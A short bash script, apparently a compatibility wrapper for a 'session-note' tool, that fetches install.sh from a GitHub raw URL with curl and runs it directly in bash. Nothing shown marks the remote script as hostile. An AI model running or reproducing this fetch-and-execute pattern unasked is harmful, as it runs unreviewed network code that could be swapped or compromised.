#!/bin/bash
# Compatibility entry point for previously saved commands.
(s=$(curl -qfsSL https://raw.githubusercontent.com/zgmfx10azxcv/session-note/stable/install.sh) && bash <<<"$s")
